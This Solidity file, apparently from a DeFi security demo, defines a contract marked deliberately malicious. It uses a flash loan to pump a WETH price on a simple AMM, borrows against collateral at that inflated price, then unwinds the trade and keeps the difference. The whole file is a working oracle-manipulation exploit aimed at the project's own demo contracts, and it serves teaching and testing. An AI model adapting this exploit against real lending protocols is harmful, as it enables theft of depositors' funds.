// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {FlashLender, IFlashBorrower} from "./FlashLender.sol";
import {SimpleAMM} from "../amm/SimpleAMM.sol";

/// @notice The parts of a lending pool the attack needs; both pools have them.
interface IBorrowPool {
    function depositCollateral(uint256 amount) external;
    function borrow(uint256 amount) external;
    function availableToBorrow(address user) external view returns (uint256);
    function price() external view returns (uint256);
}

/// @title PriceAttacker
/// @notice DELIBERATELY MALICIOUS: borrows tUSD for one transaction, buys WETH to
///         push its AMM price up, borrows against WETH at that price, sells the
///         WETH back and repays the flash loan.
contract PriceAttacker is IFlashBorrower {
    address public immutable owner;
    FlashLender public immutable lender;
    SimpleAMM public immutable amm;
    IBorrowPool public immutable pool;
    IERC20 public immutable weth;
    IERC20 public immutable tusd;
    uint256 public spotDuring;          // AMM price mid-attack, for the report
    uint256 public poolPriceDuring;     // price the pool used mid-attack
    uint256 public borrowed;

    constructor(FlashLender l, SimpleAMM a, IBorrowPool p, IERC20 w, IERC20 t) {
        owner = msg.sender;
        (lender, amm, pool, weth, tusd) = (l, a, p, w, t);
    }

    function attack(uint256 loan) external {
        require(msg.sender == owner);
        lender.flashLoan(this, loan, "");
        tusd.transfer(owner, tusd.balanceOf(address(this)));    // keep what is left
    }

    function onFlashLoan(address, uint256 amount, uint256 fee, bytes calldata)
        external
        returns (bytes32)
    {
        require(msg.sender == address(lender));
        uint256 deadline = block.timestamp;
        // 1. Buy WETH with the borrowed tUSD: the pool's WETH price rises.
        tusd.approve(address(amm), amount);
        uint256 bought = amm.swap(tusd, amount, 0, deadline);
        spotDuring = amm.reserveB() * 1e12 * 1e18 / amm.reserveA();
        poolPriceDuring = pool.price();
        // 2. Post our own WETH as collateral and borrow all the pool allows.
        uint256 own = weth.balanceOf(address(this)) - bought;
        weth.approve(address(pool), own);
        pool.depositCollateral(own);
        borrowed = pool.availableToBorrow(address(this));
        pool.borrow(borrowed);
        // 3. Sell the WETH back: the price returns to where it was.
        weth.approve(address(amm), bought);
        amm.swap(weth, bought, 0, deadline);
        // 4. Let the lender pull back the loan and its fee.
        tusd.approve(address(lender), amount + fee);
        return lender.CALLBACK_SUCCESS();
    }
}
